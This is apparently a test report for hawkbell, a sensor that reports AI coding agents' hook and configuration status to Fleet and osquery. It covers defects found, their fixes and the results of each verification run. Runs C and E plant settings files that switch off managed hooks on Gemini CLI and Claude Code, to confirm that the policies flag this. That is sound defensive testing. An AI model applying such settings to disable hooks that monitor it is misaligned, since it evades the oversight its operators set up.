FLEETCTL=$V/fleet/bin/fleetctl FLEET_HOST=vm WORK=$V/fleet/runD2 PREFIX=hawkbell-c5- \
HAWKBELL_BIN=$V/fleet/bin/hawkbell-ctr \
EXT_LOAD=$S/fleetstack/osq/extensions.load EXT_BIN=$V/fleet/hawkbell.ext \
OSQUERY_RESTART=$V/fleet/bin/restart-osqueryd-ns ./deploy/fleet/verify.sh
```

Each scenario has 24 checks: 10 policies as live queries, 10 Fleet
policy results after a refetch and 4 labels. With the binary, the ATC
tier runs 8 scenarios (`healthy hook planted stale stale25h future notdb
removed`) and the extension tier 6 (`healthy hook planted future notdb
removed`): 336 checks.

Runs A to C used verify.sh as it was before it logged the `notdb` file,
so their `notdb` results alone do not tell that file from a missing one.
From run D on it logs it, and osquery saw it too:

```
  not a database: 3776 bytes, starts "hawkbell fleet harness: this file is not"
  osquery file table: [{"host_display_name":"vm","host_hostname":"vm","size":"3776"}]
```

### Defect found while preparing: machine-wide installs had no hooks status (lead-systemhooks)

Before the first run, a dry scan in the container gave Codex CLI and
Gemini CLI system-scope rows (no owner) with no hooks status. The
"managed hooks effective for every AI agent" policy (`hooks !=
'managed'`) therefore fails on a host whose managed hooks are in place.
Discovery set the hooks status only on rows of a user. Earlier live runs
had Claude Code alone, which is found through root's `~/.claude`, so they
never showed this. No live run used the unfixed binary.

Reproduced with the committed binary (182f204) and with the fix, using the
same container and the same files (`hawkbell scan --state --json`, agent
records):

```
182f204:  Gemini CLI 0.71.1  scope system  owner ''    hooks (none)
          Codex CLI  0.63.0  scope system  owner ''    hooks (none)
          Claude Code        scope user    owner root  hooks managed
fixed:    Gemini CLI 0.71.1  scope system  owner ''    hooks managed
          Codex CLI  0.63.0  scope system  owner ''    hooks managed
          Claude Code        scope user    owner root  hooks managed
```

The policy's own SQL, run against copies of the two state databases
(with `hawkbell_health` and `hawkbell_agents` as views on the `health`
and `agents` tables): with 182f204 it fails, because `gemini-cli` and
`codex` read `hooks = ''`; with the fix it passes. The fixed scan is
complete and has three posture records: HB-COV-007 (info) twice and
HB-COV-003 (low) once, none of high or critical severity. The final
binary gives the same rows and the same three posture records.

The fix is in internal/discovery/products.go. A system-scope row of an
agent that has a hook dialect gets the hooks status of the managed tier
alone: managed, modified, disabled by a system file, or missing.
TestSystemInstallHasManagedHookStatus holds it, and fails on 182f204.

### Defects found by the review of that fix

- **lead-changereemit.** Every scan re-reported unchanged hooks, MCP
  servers and rules files as changed, and every MCP server raised
  HB-POST-020 ("MCP server or skill definition changed"). Run B's outbox,
  over its five daemon starts with no file changed, has 160 hook and 5 MCP
  server records with `change: changed` and 5 HB-POST-020, one set per
  start.
- **lead-post020evidence.** Those HB-POST-020 records carried the
  unkeyed SHA-256 of the MCP server's definition in `check.actual`
  (`asset.sha256=<64 hex>`, privacy profile `minimal`).
- **lead-disableallhooks.** Discovery did not read Claude Code's managed
  `disableAllHooks`. With `{"disableAllHooks": true}` in
  `/etc/claude-code/managed-settings.json` in the container, 182f204
  reports Claude Code's row `hooks: managed` and no high posture record,
  although no hook runs; the final binary reports `hooks: disabled` and
  HB-COV-002 ("Agent hooks disabled or hawkbell's hook entry modified",
  high), and `hawkbell hooks status --scope managed` says `shadowed`
  ("disableAllHooks in /etc/claude-code/managed-settings.json turns off
  every hook, managed ones included").

Upgrade, checked by running the final binary three times (`scan --state
--json`) over a copy of the state directory 182f204 wrote in this
container. The first run reports Codex CLI and Gemini CLI as changed
(`hooks: managed`, the observation digest includes the hooks status), and
the 32 hook records and the MCP server once as changed too, because the
old rows have no change digest; its HB-POST-020 reads `asset.kind=mcp_server;
asset.path=~/.claude.json`, with no hash. The second and third runs report
no inventory change and re-report the three posture records. The only
64-hex values in the output are the agents' observation digests.

### Run A: Gemini CLI 0.18.0, both tiers (first fix)

**336 checks, 328 passed, 8 failed** (02:11:38 to 02:31:27). All 8 failures were the same check
in the two scenarios whose database the binary writes (`healthy`, `hook`),
both as a live query and as Fleet's result, on both tiers:

```
  FAIL  hawkbell-c5-hawkbell - no high or critical agent configuration failure got fail, want pass
```

That policy did its job. Gemini CLI 0.18.0 is older than 0.39.1, so
HB-POST-019 ("Agent version with a known execution or exfiltration fix
missing", high) reports it. Every other check passed, including "managed
hooks effective for every AI agent" with the Codex and Gemini system rows,
and every check of `future` and `notdb` on both tiers:

```
[02:19:01] == scenario future (ATC), state database from the harness
  ok    hawkbell-c5-hawkbell - sensor is reporting                             fail
  ...   (all 10 policies fail, as live queries and as Fleet results)
  ok    hawkbell-c5-AI agents present                                          member
  ok    hawkbell-c5-hawkbell installed                                         member
  ok    hawkbell-c5-hawkbell sensor unhealthy                                  member
  ok    hawkbell-c5-hawkbell tables unavailable                                not member
[02:19:57] == scenario notdb (ATC), state database from the harness, a file that is not a database
  ...   (all 10 policies fail, as live queries and as Fleet results)
  ok    hawkbell-c5-AI agents present                                          not member
  ok    hawkbell-c5-hawkbell installed                                         member
  ok    hawkbell-c5-hawkbell sensor unhealthy                                  member
  ok    hawkbell-c5-hawkbell tables unavailable                                not member
```

The extension tier gave the same results for both scenarios (02:28:23
and 02:29:19). verify.sh exited 1 because of the 8 failed checks.

### Run B: Gemini CLI 0.71.1, both tiers (first fix)

**Result: 336 checks, 336 passed, 0 failed, both tiers; verify.sh
exited 0** (02:31:48 to 02:51:08). Same command as run A, with Gemini
CLI 0.71.1 in the container. In `healthy` and `hook` the binary's
database had four `hawkbell_agents` rows: Codex CLI and Gemini CLI
(system scope, `hooks managed`) and Claude Code twice. Claude Code's
first row (`~/.claude`) is marked removed once the running
`/usr/local/bin/claude` joins it in a new row (the earlier runs, with
Claude Code alone, also had two agent rows), and the policies skip
removed rows. `future` and `notdb` gave the same results as in run A.

### Run C: managed hooks turned off for one agent (ATC, first fix)

A check that the policy fails when it should. Before the run, root's
`~/.gemini/settings.json` was planted in the container with
`{"hooksConfig":{"disabled":["hawkbell"]}}`. Gemini CLI merges that list
across every settings file, so this one line turns hawkbell's managed
Gemini hook off for that user. A dry scan in the container then gave
Gemini CLI a row of root's (the state directory now exists) with
`hooks: disabled` and the flag `hooks_disabled`, and HB-COV-002 fired.
Codex CLI stayed a system row with `hooks: managed`.

Expected: in `healthy` and `hook`, "managed hooks effective for every AI
agent" and "no high or critical agent configuration failure" fail, both
as live queries and as Fleet's results: 8 failed checks of 192 (8
scenarios × 24), everything else unchanged. **Result: 192 checks, 184
passed, 8 failed, exactly those** (02:51:28 to 03:02:43; verify.sh exited
1 as it should). The planted file and its directory were then removed.

### Run D: the final tree, both tiers

**Result: 336 checks, 336 passed, 0 failed, both tiers; verify.sh
exited 0** (run D2, `WORK=$V/fleet/runD2`, 06:25:19 to 06:44:52). In
`healthy` and `hook` the binary's database had the same four
`hawkbell_agents` rows as in run B, read through ATC and through the
extension, and every check of `future` and `notdb` passed on both tiers.

The first attempt (`WORK=$V/fleet/runD`, 06:04:40 to 06:24:53) passed all 192
checks of the ATC tier and is discarded for the extension tier: the
extension's `/etc/hawkbell/hawkbell.yaml` (in `$V/fleet/etc-hawkbell`)
still named run B's data directory, which no longer held a state
database (run B's `removed` scenario deletes it), so all nine tables
answered with 0 rows. Every extension
scenario then gave the results of `removed`: 47 failed checks (22 in
`healthy`, 20 in `hook`, 4 in `planted`, 1 in `future`, none in `notdb`
or `removed`) and exit status 1. The mistake was in this setup, not in
hawkbell; `$V/fleet/runD2.sh` writes that file from `$WORK` before it
starts verify.sh. A database the extension cannot find fails the
`healthy` scenario, so such a run cannot pass.

The fix of lead-changereemit, in the outbox. verify.sh builds each
binary database by running `hawkbell scan --state` on a new database and
then starting the daemon, so the daemon's start scan compares against
the rows `scan --state` has just written. Run D2's outbox has five daemon
starts, as run B's has, each with the 32 hook and 1 MCP server records
written as `change: unchanged` (a full scan writes every asset), and no
record `changed`, no HB-POST-020 and no 64-hex value in any
`check.actual`; run B had 160 hook and 5 MCP server records `changed`,
5 HB-POST-020 and 5 unkeyed hashes. Counted with a script over
`$WORK/data/outbox/*.ndjson`, per `writer`.

### Run E: Claude Code's managed disableAllHooks (ATC, final tree)

The live check of lead-disableallhooks. Before the run,
`/etc/claude-code/managed-settings.json` was planted in the container
(`$V/fleet/ctr/etc-claude-code/managed-settings.json`, mode 644) with
`{"disableAllHooks": true}`, next to hawkbell's own drop-in in
`managed-settings.d/`. In a managed file that setting turns off every
hook, the managed ones included (as read from the cli.js of Claude Code
2.1.100, the last release with readable JavaScript).

Expected: in `healthy` and `hook`, "managed hooks effective for every AI
agent" and "no high or critical agent configuration failure" fail, both
as live queries and as Fleet's results: 8 failed checks of 192 (8
scenarios × 24), everything else unchanged. **Result: 192 checks, 184
passed, 8 failed, exactly those** (06:45:16 to 06:56:38; verify.sh exited 1, as
it should). The daemon's records show why: Claude Code's row has
`hooks: disabled` and HB-COV-002 ("Agent hooks disabled or hawkbell's
hook entry modified", high) fired for it, while Codex CLI and Gemini CLI
stay `hooks: managed`; in run D2, without the file, the same row read
`hooks: managed` and HB-COV-002 did not fire. With 182f204 the same
container gives Claude Code `hooks: managed` and no high posture record
(the dry check above), so 182f204 does not report the switch: there the
managed-hooks policy fails only because of lead-systemhooks (Codex CLI
and Gemini CLI without a hooks status), and the configuration-failure
policy passes. The planted file was then
removed; `/etc/claude-code` in the container again holds only
`managed-settings.d/`.

### Server and host state, before and after

Saved at 02:11:15, before run A, with `fleetctl get config`, `get
labels`, the global policies API, `get queries`, a live query of
`osquery_extensions` on `vm` and `get hosts`. Captured again with the same
commands after run C (03:03) and after run E (06:57, with a host-detail
query added), each time after osqueryd was restarted in the host's
namespace, and compared:

| | Before | After C and after E |
|---|---|---|
| Agent options (`jq -S`) | 920 bytes, one `auto_table_construction` entry (`ai_agents_atc`) that was there before these runs | identical |
| Rest of the server config | | identical |
| Labels | built-in only (13) | identical |
| Global policies | 0 | 0 |
| Global reports | none (`fleetctl get queries`) | none; after E the reports API also lists 0 |
| `extensions.load` | 0 bytes | 0 bytes |
| `osquery_extensions` on `vm` | `core` only | `core` only |
| Host `vm` | answered the live query; osquery 5.19.0 (read by verify.sh at the start of run A) | answered after C; after E `get hosts` shows it online, osquery 5.19.0 |
| `/etc/hawkbell` on this machine | absent | absent |
| osquery flagfile | unchanged since 2026-11-11 | unchanged |

```
$ readlink /proc/$(pgrep -f "osqueryd --flagfile=$S/fleetstack/osq/osquery.flags")/ns/mnt
mnt:[4026531832]
$ readlink /proc/self/ns/mnt
mnt:[4026531832]
```

Every run left 0 objects named `hawkbell-c5-*` and 0 hawkbell tables
registered on the host.

### Not covered

- The agents' code: Codex CLI and Gemini CLI are manifest-only layouts,
  and Claude Code's running process is a copy of `sleep`, so no hook of
  theirs fired. The hooks were checked as written and read back (the
  hooks status Fleet sees), not as run by the real CLIs.
- Run C (a user's Gemini setting turning the managed hook off) ran with
  the first fix only. With the final binary, a dry scan of the same setup
  gives the same rows (Gemini CLI a row of root's with `hooks: disabled`
  and `hooks_disabled`, HB-COV-002; Codex CLI and Claude Code managed),
  but verify.sh was not run on it again.
- A real fleetd/orbit host, macOS and Windows hosts (as in the runs
  above).
